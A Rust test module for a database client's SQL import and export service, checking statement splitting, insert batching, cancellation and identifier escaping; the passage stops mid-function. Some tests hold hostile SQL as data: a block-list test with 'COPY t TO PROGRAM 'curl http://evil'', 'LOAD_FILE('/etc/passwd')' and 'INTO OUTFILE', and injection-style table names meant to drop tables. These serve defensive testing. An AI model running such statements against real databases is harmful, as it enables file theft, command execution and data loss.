#[cfg(test)]
mod tests {
    use super::super::sql_transfer::{
        build_coalesced_insert_batch_sql, export_sql_impl, import_sql_impl, split_sql_script,
    };
    use crate::drivers::sqlite::SqliteConnection;
    use crate::drivers::DatabaseConnection;
    use crate::models::transfer::{SqlExportOptions, SqlImportOptions, TransferProgress};
    use crate::models::{CellValue, DatabaseDriver};
    use crate::services::data_transfer::{register_cancellation_token, trigger_cancellation};

    // M2 regression tests: unsafe SQL import statements must be rejected before execution.
    #[tokio::test]
    async fn test_import_sql_blocks_attach_outfile_program_loadfile() {
        use crate::error::AppError;

        let conn = SqliteConnection::open_in_memory().expect("open sqlite");

        let cases: Vec<(&str, &str)> = vec![
            // (file content, description)
            ("ATTACH DATABASE '/tmp/pwn.db' AS pwn;", "ATTACH DATABASE"),
            ("attach '/tmp/pwn.db' as pwn;", "lowercase attach"),
            ("SELECT * FROM t INTO OUTFILE '/tmp/x';", "INTO OUTFILE"),
            ("SELECT * FROM t INTO DUMPFILE '/tmp/x';", "INTO DUMPFILE"),
            ("COPY t TO PROGRAM 'curl http://evil';", "COPY TO PROGRAM"),
            ("SELECT LOAD_FILE('/etc/passwd');", "LOAD_FILE("),
            (
                "  \n-- comment\nATTACH DATABASE 'x.db' AS x;",
                "ATTACH after comment/whitespace",
            ),
        ];

        for (content, desc) in cases {
            let dir = tempfile::tempdir().expect("tempdir");
            let file_path = dir.path().join("unsafe.sql");
            std::fs::write(&file_path, content).expect("write sql file");

            let opts = SqlImportOptions {
                connection_id: "test-m2".to_string(),
                database: None,
                schema: None,
                file_path: file_path.to_string_lossy().to_string(),
                error_policy: "continue".to_string(),
                job_id: None,
            };

            let err = import_sql_impl(&conn, &opts, None::<fn(_)>)
                .await
                .expect_err(&format!("must reject unsafe import: {}", desc));
            match err {
                AppError::InvalidInput(msg) => {
                    assert!(
                        msg.contains("Blocked potentially unsafe SQL import statement"),
                        "unexpected error for {}: {}",
                        desc,
                        msg
                    );
                }
                other => panic!("expected InvalidInput for {}, got: {:?}", desc, other),
            }
        }
    }

    #[tokio::test]
    async fn test_import_sql_allows_safe_statements_still_executes() {
        let conn = SqliteConnection::open_in_memory().expect("open sqlite");

        let dir = tempfile::tempdir().expect("tempdir");
        let file_path = dir.path().join("safe.sql");
        std::fs::write(
            &file_path,
            "CREATE TABLE m2_safe (id INT);\nINSERT INTO m2_safe VALUES (1);",
        )
        .expect("write sql file");

        let opts = SqlImportOptions {
            connection_id: "test-m2-safe".to_string(),
            database: None,
            schema: None,
            file_path: file_path.to_string_lossy().to_string(),
            error_policy: "abort".to_string(),
            job_id: None,
        };

        let res = import_sql_impl(&conn, &opts, None::<fn(_)>)
            .await
            .expect("safe import must succeed");
        assert_eq!(res.failed_statements, 0);
        assert!(res.successful_statements >= 2);
    }

    #[test]
    fn test_split_sql_script_with_delimiter_directive() {
        let script = r#"
CREATE TABLE users (id INT, name VARCHAR(50));
INSERT INTO users VALUES (1, 'Hello; world');

DELIMITER $$
CREATE PROCEDURE GetUsers()
BEGIN
    SELECT * FROM users;
END$$
DELIMITER ;

SELECT * FROM users;
"#;

        let stmts = split_sql_script(script);
        assert_eq!(stmts.len(), 4);
        assert!(stmts[0].contains("CREATE TABLE users"));
        assert!(stmts[1].contains("INSERT INTO users VALUES (1, 'Hello; world')"));
        assert!(stmts[2].contains("CREATE PROCEDURE GetUsers"));
        assert!(!stmts[2].contains("DELIMITER"));
        assert_eq!(stmts[3], "SELECT * FROM users");
    }

    #[test]
    fn test_split_sql_script_with_non_ascii_and_comments() {
        let script = r#"
-- คอมเมนต์เริ่มต้นสคริปต์
INSERT INTO users VALUES (1, 'สวัสดีครับ ประเทศไทย 🇹🇭'); -- คอมเมนต์ท้ายบรรทัดภาษาไทย
INSERT INTO users VALUES (2, 'คำอธิบาย # ไม่ใช่คอมเมนต์'); # คอมเมนต์แบบแฮช
SELECT * FROM users WHERE name = 'ทดสอบ'; -- ปิดท้าย
"#;

        let stmts = split_sql_script(script);
        assert_eq!(stmts.len(), 3);
        assert!(stmts[0].contains("สวัสดีครับ ประเทศไทย 🇹🇭"));
        assert!(stmts[1].contains("คำอธิบาย # ไม่ใช่คอมเมนต์"));
        assert!(stmts[2].contains("ทดสอบ"));
    }

    #[tokio::test]
    async fn test_export_and_import_sql_sqlite() {
        let conn = SqliteConnection::open_in_memory().expect("open sqlite");

        // Prepare source database
        conn.execute_query(
            "CREATE TABLE \"products\" (id INTEGER PRIMARY KEY, title TEXT NOT NULL, price REAL);",
        )
        .await
        .expect("create table");

        conn.execute_query(
            "INSERT INTO \"products\" (id, title, price) VALUES (1, 'MacBook', 1999.99), (2, 'iPad', 799.50);",
        )
        .await
        .expect("insert products");

        let temp_dir = std::env::temp_dir();
        let dump_path = temp_dir.join(format!("datacore_test_dump_{}.sql", uuid::Uuid::new_v4()));
        let dump_file_str = dump_path.to_str().unwrap().to_string();

        let export_opts = SqlExportOptions {
            connection_id: "test".to_string(),
            database: None,
            schema: None,
            tables: vec!["products".to_string()],
            file_path: dump_file_str.clone(),
            include_drop_table: true,
            include_structure: true,
            include_data: true,
            batch_size: Some(500),
            job_id: None,
        };

        let export_res = export_sql_impl(&conn, DatabaseDriver::Sqlite, &export_opts)
            .await
            .expect("export sql");

        assert_eq!(export_res.total_tables, 1);
        assert_eq!(export_res.total_rows, 2);
        assert!(export_res.file_size_bytes > 0);

        // Now import into a fresh in-memory SQLite connection
        let conn2 = SqliteConnection::open_in_memory().expect("open second sqlite");

        let import_opts = SqlImportOptions {
            connection_id: "test2".to_string(),
            database: None,
            schema: None,
            file_path: dump_file_str.clone(),
            error_policy: "abort".to_string(),
            job_id: None,
        };

        let import_res = import_sql_impl(&conn2, &import_opts, None::<fn(_)>)
            .await
            .expect("import sql");

        assert!(import_res.successful_statements >= 2);
        assert_eq!(import_res.failed_statements, 0);

        // Verify imported data
        let res = conn2
            .execute_query("SELECT COUNT(*) FROM \"products\";")
            .await
            .expect("query imported table");
        assert_eq!(res.rows[0][0], CellValue::Integer(2));

        // Clean up temp file
        let _ = std::fs::remove_file(dump_path);
    }

    #[tokio::test]
    async fn test_export_sql_empty_tables_exports_all_tables() {
        let conn = SqliteConnection::open_in_memory().expect("open sqlite");

        conn.execute_query("CREATE TABLE t1 (id INT);")
            .await
            .expect("create t1");
        conn.execute_query("CREATE TABLE t2 (id INT);")
            .await
            .expect("create t2");
        conn.execute_query("INSERT INTO t1 VALUES (1), (2);")
            .await
            .expect("insert t1");
        conn.execute_query("INSERT INTO t2 VALUES (10);")
            .await
            .expect("insert t2");

        let temp_dir = std::env::temp_dir();
        let dump_path = temp_dir.join(format!("datacore_dump_all_{}.sql", uuid::Uuid::new_v4()));
        let dump_file_str = dump_path.to_str().unwrap().to_string();

        let export_opts = SqlExportOptions {
            connection_id: "test".to_string(),
            database: None,
            schema: None,
            tables: vec![], // Empty tables should fallback to all tables
            file_path: dump_file_str.clone(),
            include_drop_table: true,
            include_structure: true,
            include_data: true,
            batch_size: Some(1), // Test pagination with batch_size = 1
            job_id: None,
        };

        let export_res = export_sql_impl(&conn, DatabaseDriver::Sqlite, &export_opts)
            .await
            .expect("export sql");

        assert_eq!(export_res.total_tables, 2);
        assert_eq!(export_res.total_rows, 3);

        let content = std::fs::read_to_string(&dump_path).expect("read dump");
        assert!(content.contains("Table structure and data for `t1`"));
        assert!(content.contains("Table structure and data for `t2`"));

        let _ = std::fs::remove_file(dump_path);
    }

    #[tokio::test]
    async fn test_import_sql_abort_rolls_back_on_cancellation() {
        let conn = SqliteConnection::open_in_memory().expect("open sqlite");
        conn.execute_query("CREATE TABLE tx_test (id INT PRIMARY KEY);")
            .await
            .expect("create table");

        let temp_dir = std::env::temp_dir();
        let sql_path = temp_dir.join(format!(
            "datacore_cancel_import_{}.sql",
            uuid::Uuid::new_v4()
        ));
        std::fs::write(
            &sql_path,
            "INSERT INTO tx_test VALUES (1);\nINSERT INTO tx_test VALUES (2);\n",
        )
        .unwrap();

        let job_id = "cancel-sql-import-job";
        register_cancellation_token(job_id);
        trigger_cancellation(job_id);

        let import_opts = SqlImportOptions {
            connection_id: "test".to_string(),
            database: None,
            schema: None,
            file_path: sql_path.to_str().unwrap().to_string(),
            error_policy: "abort".to_string(),
            job_id: Some(job_id.to_string()),
        };

        let res = import_sql_impl(&conn, &import_opts, None::<fn(_)>).await;
        assert!(res.is_err());

        let count_res = conn
            .execute_query("SELECT COUNT(*) FROM tx_test;")
            .await
            .unwrap();
        assert_eq!(count_res.rows[0][0], CellValue::Integer(0));

        let _ = std::fs::remove_file(sql_path);
    }

    #[tokio::test]
    async fn test_export_sql_binary_blob_as_hex() {
        let conn = SqliteConnection::open_in_memory().expect("open sqlite");

        conn.execute_query("CREATE TABLE bin_test (id INT, data BLOB);")
            .await
            .expect("create bin_test");
        conn.execute_query("INSERT INTO bin_test VALUES (1, X'CAFEBABE');")
            .await
            .expect("insert blob");

        let temp_dir = std::env::temp_dir();
        let dump_path = temp_dir.join(format!("datacore_bin_dump_{}.sql", uuid::Uuid::new_v4()));
        let dump_file_str = dump_path.to_str().unwrap().to_string();

        let export_opts = SqlExportOptions {
            connection_id: "test".to_string(),
            database: None,
            schema: None,
            tables: vec!["bin_test".to_string()],
            file_path: dump_file_str.clone(),
            include_drop_table: false,
            include_structure: false,
            include_data: true,
            batch_size: Some(10),
            job_id: None,
        };

        let export_res = export_sql_impl(&conn, DatabaseDriver::Sqlite, &export_opts)
            .await
            .expect("export sql");

        assert_eq!(export_res.total_rows, 1);

        let sql_content = std::fs::read_to_string(&dump_path).expect("read dump");
        assert!(sql_content.contains("X'CAFEBABE'"));

        let _ = std::fs::remove_file(dump_path);
    }

    #[tokio::test]
    async fn test_export_sql_mssql_escapes_brackets_and_sanitizes_comments() {
        use crate::drivers::{Chunk, SchemaNode, StreamOutcome};
        use crate::error::AppError;
        use crate::models::{ColumnMeta, QueryResult};
        use async_trait::async_trait;
        use std::sync::{Arc, Mutex};

        struct RecordingMssqlConn {
            executed_sqls: Arc<Mutex<Vec<String>>>,
        }

        #[async_trait]
        impl DatabaseConnection for RecordingMssqlConn {
            async fn test_connection(&self) -> Result<u64, AppError> {
                Ok(1)
            }
            async fn execute_query(&self, sql: &str) -> Result<QueryResult, AppError> {
                self.executed_sqls.lock().unwrap().push(sql.to_string());
                Ok(QueryResult::new(vec![], vec![], 0, None))
            }
            async fn stream_query(
                &self,
                sql: &str,
                _chunk_rows: usize,
                tx: tokio::sync::mpsc::Sender<Chunk>,
            ) -> Result<StreamOutcome, AppError> {
                self.executed_sqls.lock().unwrap().push(sql.to_string());
                let cols = Arc::new(vec![ColumnMeta::new("col]name", "NVARCHAR", true)]);
                let _ = tx
                    .send(Chunk {
                        columns: cols,
                        rows: vec![vec![CellValue::Text("val".to_string())]],
                    })
                    .await;
                Ok(StreamOutcome {
                    rows_sent: 1,
                    stopped_early: false,
                })
            }
            async fn fetch_table_data(
                &self,
                _s: Option<&str>,
                _t: &str,
                _l: u32,
                _o: u32,
                _f: Option<&str>,
                _sc: Option<&str>,
                _sd: Option<&str>,
            ) -> Result<QueryResult, AppError> {
                Ok(QueryResult::new(vec![], vec![], 0, None))
            }
            async fn fetch_schema_tree(&self) -> Result<Vec<SchemaNode>, AppError> {
                Ok(vec![])
            }
            async fn commit(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn rollback(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn cancel(&self) -> Result<(), AppError> {
                Ok(())
            }
        }

        let executed = Arc::new(Mutex::new(Vec::new()));
        let conn = RecordingMssqlConn {
            executed_sqls: executed.clone(),
        };

        let dump_path =
            std::env::temp_dir().join(format!("datacore_mssql_sqli_{}.sql", uuid::Uuid::new_v4()));
        let export_opts = SqlExportOptions {
            connection_id: "mssql-test".to_string(),
            database: None,
            schema: Some("dbo]; DROP TABLE x--".to_string()),
            tables: vec!["tbl]\nDROP TABLE y;--".to_string()],
            file_path: dump_path.to_str().unwrap().to_string(),
            include_drop_table: true,
            include_structure: true,
            include_data: true,
            batch_size: Some(100),
            job_id: None,
        };

        export_sql_impl(&conn, DatabaseDriver::Mssql, &export_opts)
            .await
            .expect("mssql export succeeds");

        let sql_content = std::fs::read_to_string(&dump_path).expect("read dump");
        // Schema and table closing brackets must be doubled (]]) everywhere
        assert!(sql_content
            .contains("DROP TABLE IF EXISTS [dbo]]; DROP TABLE x--].[tbl]]\nDROP TABLE y;--];"));
        // Columns in INSERT must be bracket-quoted with ]] escaping
        assert!(sql_content.contains("([col]]name])"));
        // Comment header must sanitize newlines so table name cannot break out of `--` comment
        assert!(sql_content.contains("-- Table structure and data for `tbl] DROP TABLE y;--`"));
        assert!(!sql_content.contains("-- Table structure and data for `tbl]\n"));
        // SELECT query sent to DB must also escape ] in schema & table
        let recorded = executed.lock().unwrap();
        assert!(recorded
            .iter()
            .any(|q| q.contains("SELECT * FROM [dbo]]; DROP TABLE x--].[tbl]]")));

        let _ = std::fs::remove_file(dump_path);
    }

    #[test]
    fn test_split_sql_script_for_dialect_handles_backslash_dollar_quotes_and_hash() {
        use super::super::sql_transfer::split_sql_script_for_dialect;
        use crate::drivers::SqlDialect;

        // MySQL backslash escape inside single quotes
        let mysql_script = "INSERT INTO t VALUES ('it\\'s; fine'); SELECT 2;";
        let mysql_stmts = split_sql_script_for_dialect(mysql_script, Some(SqlDialect::Mysql));
        assert_eq!(mysql_stmts.len(), 2);
        assert_eq!(mysql_stmts[0], "INSERT INTO t VALUES ('it\\'s; fine')");
        assert_eq!(mysql_stmts[1], "SELECT 2");

        // PostgreSQL dollar-quoted function body with internal semicolons AND JSONB `#>>` operator
        let pg_script = "CREATE FUNCTION f() RETURNS void AS $$ BEGIN PERFORM 1; PERFORM 2; END; $$ LANGUAGE plpgsql;\n\
                         SELECT data #>> '{a,b}' FROM docs;\n\
                         SELECT E'esc\\';semi';";
        let pg_stmts = split_sql_script_for_dialect(pg_script, Some(SqlDialect::Postgres));
        assert_eq!(pg_stmts.len(), 3);
        assert!(pg_stmts[0].contains("PERFORM 1; PERFORM 2;"));
        assert!(pg_stmts[1].contains("#>> '{a,b}'"));
        assert_eq!(pg_stmts[2], "SELECT E'esc\\';semi'");

        // MSSQL #temp table must NOT be treated as a `#` comment
        let mssql_script = "SELECT * INTO #temp_users FROM users; SELECT * FROM #temp_users;";
        let mssql_stmts = split_sql_script_for_dialect(mssql_script, Some(SqlDialect::Mssql));
        assert_eq!(mssql_stmts.len(), 2);
        assert!(mssql_stmts[0].contains("#temp_users FROM users"));
        assert_eq!(mssql_stmts[1], "SELECT * FROM #temp_users");
    }

    #[tokio::test]
    async fn test_import_sql_propagates_begin_and_commit_errors_and_export_propagates_ddl_errors() {
        use crate::drivers::{Chunk, SchemaNode, StreamOutcome};
        use crate::error::AppError;
        use crate::models::QueryResult;
        use async_trait::async_trait;

        struct FailingTxConn {
            fail_on: &'static str,
        }

        #[async_trait]
        impl DatabaseConnection for FailingTxConn {
            async fn test_connection(&self) -> Result<u64, AppError> {
                Ok(1)
            }
            async fn execute_query(&self, sql: &str) -> Result<QueryResult, AppError> {
                if sql.to_uppercase().contains(self.fail_on) {
                    return Err(AppError::Database(format!(
                        "injected {} error",
                        self.fail_on
                    )));
                }
                Ok(QueryResult::new(vec![], vec![], 0, None))
            }
            async fn fetch_table_data(
                &self,
                _s: Option<&str>,
                _t: &str,
                _l: u32,
                _o: u32,
                _f: Option<&str>,
                _sc: Option<&str>,
                _sd: Option<&str>,
            ) -> Result<QueryResult, AppError> {
                Ok(QueryResult::new(vec![], vec![], 0, None))
            }
            async fn fetch_schema_tree(&self) -> Result<Vec<SchemaNode>, AppError> {
                Ok(vec![])
            }
            async fn commit(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn rollback(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn cancel(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn stream_query(
                &self,
                _sql: &str,
                _chunk_rows: usize,
                _tx: tokio::sync::mpsc::Sender<Chunk>,
            ) -> Result<StreamOutcome, AppError> {
                Ok(StreamOutcome {
                    rows_sent: 0,
                    stopped_early: false,
                })
            }
        }

        let dir = tempfile::tempdir().unwrap();
        let sql_path = dir.path().join("tx_err.sql");
        std::fs::write(&sql_path, "SELECT 1;\n").unwrap();

        let opts = SqlImportOptions {
            connection_id: "c1".to_string(),
            database: None,
            schema: None,
            file_path: sql_path.to_str().unwrap().to_string(),
            error_policy: "abort".to_string(),
            job_id: None,
        };

        let begin_err = import_sql_impl(&FailingTxConn { fail_on: "BEGIN" }, &opts, None::<fn(_)>)
            .await
            .expect_err("BEGIN failure must not be swallowed");
        assert!(begin_err.to_string().contains("BEGIN"));

        let commit_err =
            import_sql_impl(&FailingTxConn { fail_on: "COMMIT" }, &opts, None::<fn(_)>)
                .await
                .expect_err("COMMIT failure must not be swallowed");
        assert!(commit_err.to_string().contains("COMMIT"));

        // Export DDL error propagation (MySQL SHOW CREATE TABLE)
        let out_path = dir.path().join("ddl_err.sql");
        let export_opts = SqlExportOptions {
            connection_id: "c1".to_string(),
            database: None,
            schema: None,
            tables: vec!["users".to_string()],
            file_path: out_path.to_str().unwrap().to_string(),
            include_drop_table: false,
            include_structure: true,
            include_data: false,
            batch_size: Some(10),
            job_id: None,
        };
        let ddl_err = export_sql_impl(
            &FailingTxConn {
                fail_on: "SHOW CREATE TABLE",
            },
            DatabaseDriver::Mysql,
            &export_opts,
        )
        .await
        .expect_err("DDL query failure must propagate");
        assert!(ddl_err.to_string().contains("SHOW CREATE TABLE"));
        assert!(
            !out_path.exists(),
            "Failed SQL export must clean up partial file"
        );
    }

    #[tokio::test]
    async fn test_export_sql_mssql_three_part_db_schema_qualifier() {
        use crate::drivers::{Chunk, SchemaNode, StreamOutcome};
        use crate::error::AppError;
        use crate::models::{CellValue, ColumnMeta, QueryResult};
        use async_trait::async_trait;
        use std::sync::{Arc, Mutex};

        struct RecordingMssqlExportConn {
            streamed_sqls: Arc<Mutex<Vec<String>>>,
        }

        #[async_trait]
        impl DatabaseConnection for RecordingMssqlExportConn {
            async fn test_connection(&self) -> Result<u64, AppError> {
                Ok(1)
            }
            async fn execute_query(&self, _sql: &str) -> Result<QueryResult, AppError> {
                Ok(QueryResult::new(vec![], vec![], 0, None))
            }
            async fn fetch_table_data(
                &self,
                _s: Option<&str>,
                _t: &str,
                _l: u32,
                _o: u32,
                _f: Option<&str>,
                _sc: Option<&str>,
                _sd: Option<&str>,
            ) -> Result<QueryResult, AppError> {
                Ok(QueryResult::new(vec![], vec![], 0, None))
            }
            async fn fetch_schema_tree(&self) -> Result<Vec<SchemaNode>, AppError> {
                Ok(vec![])
            }
            async fn commit(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn rollback(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn cancel(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn stream_query(
                &self,
                sql: &str,
                _chunk_rows: usize,
                tx: tokio::sync::mpsc::Sender<Chunk>,
            ) -> Result<StreamOutcome, AppError> {
                self.streamed_sqls.lock().unwrap().push(sql.to_string());
                let cols = Arc::new(vec![
                    ColumnMeta::new("id", "INT", false),
                    ColumnMeta::new("name", "NVARCHAR", true),
                ]);
                let _ = tx
                    .send(Chunk {
                        columns: cols,
                        rows: vec![vec![
                            CellValue::Integer(1),
                            CellValue::Text("Widget".to_string()),
                        ]],
                    })
                    .await;
                Ok(StreamOutcome {
                    rows_sent: 1,
                    stopped_early: false,
                })
            }
        }

        let dir = tempfile::tempdir().unwrap();
        let out_path = dir.path().join("mssql_3part.sql");
        let streamed_sqls = Arc::new(Mutex::new(Vec::new()));
        let conn = RecordingMssqlExportConn {
            streamed_sqls: streamed_sqls.clone(),
        };

        let opts = SqlExportOptions {
            connection_id: "mssql-1".to_string(),
            database: None,
            schema: Some("Sales.dbo".to_string()),
            tables: vec!["Orders".to_string()],
            file_path: out_path.to_string_lossy().to_string(),
            include_drop_table: true,
            include_structure: true,
            include_data: true,
            batch_size: Some(100),
            job_id: None,
        };

        let res = export_sql_impl(&conn, DatabaseDriver::Mssql, &opts)
            .await
            .expect("mssql sql export");
        assert_eq!(res.total_rows, 1);

        let sql_output = std::fs::read_to_string(&out_path).expect("read exported sql");
        assert!(
            sql_output.contains("DROP TABLE IF EXISTS [Sales].[dbo].[Orders];"),
            "Expected 3-part DROP TABLE, got:\n{sql_output}"
        );
        assert!(
            sql_output.contains("-- DDL for [Sales].[dbo].[Orders]"),
            "Expected 3-part DDL comment, got:\n{sql_output}"
        );
        assert!(
            sql_output.contains("INSERT INTO [Sales].[dbo].[Orders] ([id], [name]) VALUES"),
            "Expected 3-part INSERT INTO, got:\n{sql_output}"
        );
        assert!(
            !sql_output.contains("[Sales.dbo]"),
            "Must not emit malformed [Sales.dbo] bracket qualifier:\n{sql_output}"
        );

        let recorded = streamed_sqls.lock().unwrap();
        assert_eq!(
            recorded.as_slice(),
            &["SELECT * FROM [Sales].[dbo].[Orders];".to_string()]
        );
    }

    #[test]
    fn test_build_use_schema_sql_and_parse_source_directive() {
        use crate::drivers::SqlDialect;
        use crate::services::sql_transfer::{build_use_schema_sql, parse_source_directive};

        assert_eq!(
            build_use_schema_sql("test_data", Some(SqlDialect::Mysql)).as_deref(),
            Some("USE `test_data`")
        );
        assert_eq!(
            build_use_schema_sql("sales", Some(SqlDialect::Postgres)).as_deref(),
            Some("SET search_path TO \"sales\"")
        );
        assert_eq!(
            build_use_schema_sql("dbo", Some(SqlDialect::Mssql)).as_deref(),
            Some("USE [dbo]")
        );
        assert_eq!(build_use_schema_sql("  ", Some(SqlDialect::Mysql)), None);

        assert_eq!(
            parse_source_directive("source load_departments.dump ;").as_deref(),
            Some("load_departments.dump")
        );
        assert_eq!(
            parse_source_directive("SOURCE 'sub/init.sql';").as_deref(),
            Some("sub/init.sql")
        );
        assert_eq!(
            parse_source_directive("\\. load_salaries1.dump").as_deref(),
            Some("load_salaries1.dump")
        );
        assert_eq!(parse_source_directive("SELECT 1;"), None);
    }

    #[tokio::test]
    async fn test_import_sql_supports_source_directives_and_rejects_cycles() {
        use crate::models::transfer::{SqlImportOptions, TransferProgress};
        use crate::services::sql_transfer::import_sql_impl;

        let dir = tempfile::tempdir().unwrap();
        let main_sql = dir.path().join("employees.sql");
        let dump_file = dir.path().join("load_departments.dump");

        std::fs::write(
            &dump_file,
            "INSERT INTO departments VALUES (1, 'Engineering');\n",
        )
        .unwrap();
        std::fs::write(
            &main_sql,
            "CREATE TABLE departments (id INT PRIMARY KEY, name TEXT);\nsource load_departments.dump ;\n",
        )
        .unwrap();

        let conn = SqliteConnection::open_in_memory().unwrap();
        let opts = SqlImportOptions {
            connection_id: "sqlite-test".to_string(),
            database: None,
            schema: None,
            file_path: main_sql.to_string_lossy().to_string(),
            error_policy: "abort".to_string(),
            job_id: None,
        };

        let res = import_sql_impl(&conn, &opts, None::<fn(TransferProgress)>)
            .await
            .expect("import with source directive should succeed");
        assert_eq!(res.successful_statements, 2);
        assert_eq!(res.failed_statements, 0);

        let rows = conn
            .execute_query("SELECT name FROM departments WHERE id = 1")
            .await
            .unwrap();
        assert_eq!(rows.rows.len(), 1);

        // Cyclic source must fail safely
        let cyclic_sql = dir.path().join("cyclic.sql");
        std::fs::write(&cyclic_sql, "source cyclic.sql;\n").unwrap();
        let cyclic_opts = SqlImportOptions {
            connection_id: "sqlite-test".to_string(),
            database: None,
            schema: None,
            file_path: cyclic_sql.to_string_lossy().to_string(),
            error_policy: "abort".to_string(),
            job_id: None,
        };
        let err = import_sql_impl(&conn, &cyclic_opts, None::<fn(TransferProgress)>)
            .await
            .unwrap_err();
        assert!(err.to_string().contains("Cyclic SQL source directive"));
    }

    #[tokio::test]
    async fn test_import_sql_prescan_progress_and_continue_on_error_batch_fallback() {
        use crate::models::transfer::{SqlImportOptions, TransferProgress};
        use crate::services::sql_transfer::{import_sql_impl, pre_scan_sql_sources};
        use std::sync::{Arc, Mutex};

        let dir = tempfile::tempdir().unwrap();
        let main_sql = dir.path().join("main.sql");
        let big_dump = dir.path().join("big.dump");

        let mut dump_content = String::new();
        for i in 1..=20 {
            if i == 10 {
                // Invalid table in middle of batch to exercise per-statement fallback
                dump_content.push_str("INSERT INTO missing_tbl VALUES (10, 'bad');\n");
            } else {
                dump_content.push_str(&format!(
                    "INSERT INTO items VALUES ({}, 'item_{}');\n",
                    i, i
                ));
            }
        }
        std::fs::write(&big_dump, &dump_content).unwrap();
        std::fs::write(
            &main_sql,
            "CREATE TABLE items (id INT PRIMARY KEY, name TEXT);\nsource big.dump;\n",
        )
        .unwrap();

        let (total_bytes, total_files) = pre_scan_sql_sources(&main_sql).unwrap();
        assert_eq!(total_files, 2);
        assert!(total_bytes > dump_content.len() as u64);

        let conn = SqliteConnection::open_in_memory().unwrap();
        let events: Arc<Mutex<Vec<TransferProgress>>> = Arc::new(Mutex::new(Vec::new()));
        let events_clone = events.clone();

        let opts = SqlImportOptions {
            connection_id: "sqlite-test".to_string(),
            database: None,
            schema: None,
            file_path: main_sql.to_string_lossy().to_string(),
            error_policy: "continue".to_string(),
            job_id: None,
        };

        let res = import_sql_impl(
            &conn,
            &opts,
            Some(move |p: TransferProgress| {
                events_clone.lock().unwrap().push(p);
            }),
        )
        .await
        .expect("continue_on_error import should succeed");

        assert_eq!(res.successful_statements, 20);
        assert_eq!(res.failed_statements, 1);
        assert_eq!(res.total_rows_affected, 19);

        let recorded = events.lock().unwrap();
        assert!(!recorded.is_empty());
        assert_eq!(recorded.last().unwrap().rows_imported, Some(19));
        assert_eq!(recorded[0].total_files, Some(2));
        assert_eq!(recorded[0].current_file_index, Some(1));
        assert!(
            recorded[0].percent.unwrap_or(100.0) < 50.0,
            "First statement in small main.sql should be < 50%, got {:?}",
            recorded[0].percent
        );
        assert_eq!(recorded.last().unwrap().percent, Some(100.0));
    }

    #[test]
    fn test_extract_and_coalesce_single_row_inserts() {
        let stmts = vec![
            "INSERT INTO `users` (`id`, `name`) VALUES (1, 'Alice (VALUES);');".to_string(),
            "INSERT INTO `users` (`id`, `name`) VALUES (2, 'Bob');".to_string(),
            "INSERT INTO `users` (`id`, `name`) VALUES (3, 'Carol');".to_string(),
            "INSERT INTO `orders` (`id`) VALUES (10);".to_string(),
            "INSERT INTO `users` (`id`, `name`) VALUES (4, 'Dave') ON DUPLICATE KEY UPDATE name='Dave';".to_string(),
            "INSERT INTO `users` (`id`, `name`) SELECT id, name FROM archive;".to_string(),
        ];

        let coalesced = build_coalesced_insert_batch_sql(&stmts);
        let expected = "\
INSERT INTO `users` (`id`, `name`) VALUES
(1, 'Alice (VALUES);'),
(2, 'Bob'),
(3, 'Carol')
;
INSERT INTO `orders` (`id`) VALUES
(10)
;
INSERT INTO `users` (`id`, `name`) VALUES (4, 'Dave') ON DUPLICATE KEY UPDATE name='Dave'
;
INSERT INTO `users` (`id`, `name`) SELECT id, name FROM archive
;";
        assert_eq!(coalesced, expected);
    }

    #[test]
    fn test_coalesce_chunks_at_1000_rows_limit() {
        let stmts: Vec<String> = (1..=1005)
            .map(|i| format!("INSERT INTO items (id) VALUES ({});", i))
            .collect();
        let coalesced = build_coalesced_insert_batch_sql(&stmts);
        let insert_count = coalesced.matches("INSERT INTO items (id) VALUES").count();
        assert_eq!(insert_count, 2);
    }

    #[tokio::test]
    async fn test_import_sql_coalesces_150_single_row_inserts_with_continue_on_error() {
        let dir = tempfile::tempdir().unwrap();
        let sql_path = dir.path().join("bulk_single_inserts.sql");
        let mut script = String::from("CREATE TABLE items (id INTEGER PRIMARY KEY, val TEXT);\n");
        for i in 1..=150 {
            if i == 75 {
                // Trigger duplicate PK in the middle of the batch to exercise fallback too
                script.push_str("INSERT INTO items (id, val) VALUES (74, 'dup');\n");
            } else {
                script.push_str(&format!(
                    "INSERT INTO items (id, val) VALUES ({}, 'row-{}');\n",
                    i, i
                ));
            }
        }
        std::fs::write(&sql_path, script).unwrap();

        let conn = SqliteConnection::open_in_memory().unwrap();
        let opts = SqlImportOptions {
            connection_id: "sqlite-test".to_string(),
            database: None,
            schema: None,
            file_path: sql_path.to_string_lossy().to_string(),
            error_policy: "continue".to_string(),
            job_id: None,
        };

        let res = import_sql_impl(&conn, &opts, None::<fn(TransferProgress)>)
            .await
            .expect("import should succeed");
        assert_eq!(res.successful_statements, 150);
        assert_eq!(res.failed_statements, 1);
        assert_eq!(res.total_rows_affected, 149);

        let count_res = conn
            .execute_query("SELECT COUNT(*) FROM items")
            .await
            .unwrap();
        assert_eq!(count_res.rows[0][0], CellValue::Integer(149));
    }

    #[tokio::test]
    async fn test_import_sql_postgres_non_transactional_and_psql_connect() {
        use crate::drivers::{Chunk, SchemaNode, StreamOutcome};
        use crate::error::AppError;
        use crate::models::QueryResult;
        use crate::services::sql_transfer::{
            import_sql_with_connector_impl, SqlConnectionConnector,
        };
        use async_trait::async_trait;
        use std::sync::{Arc, Mutex};

        struct RecordingPgConn {
            db_name: String,
            log: Arc<Mutex<Vec<(String, String)>>>,
            fail_open_drop: bool,
        }

        #[async_trait]
        impl DatabaseConnection for RecordingPgConn {
            async fn test_connection(&self) -> Result<u64, AppError> {
                Ok(1)
            }
            async fn execute_query(&self, sql: &str) -> Result<QueryResult, AppError> {
                if self.fail_open_drop && sql.to_uppercase().contains("DROP DATABASE") {
                    return Err(AppError::Database(
                        "ERROR: cannot drop the currently open database".to_string(),
                    ));
                }
                self.log
                    .lock()
                    .unwrap()
                    .push((self.db_name.clone(), sql.trim().to_string()));
                Ok(QueryResult::new(vec![], vec![], 0, None))
            }
            async fn execute_bulk_sql(&self, sql: &str) -> Result<u64, AppError> {
                self.log
                    .lock()
                    .unwrap()
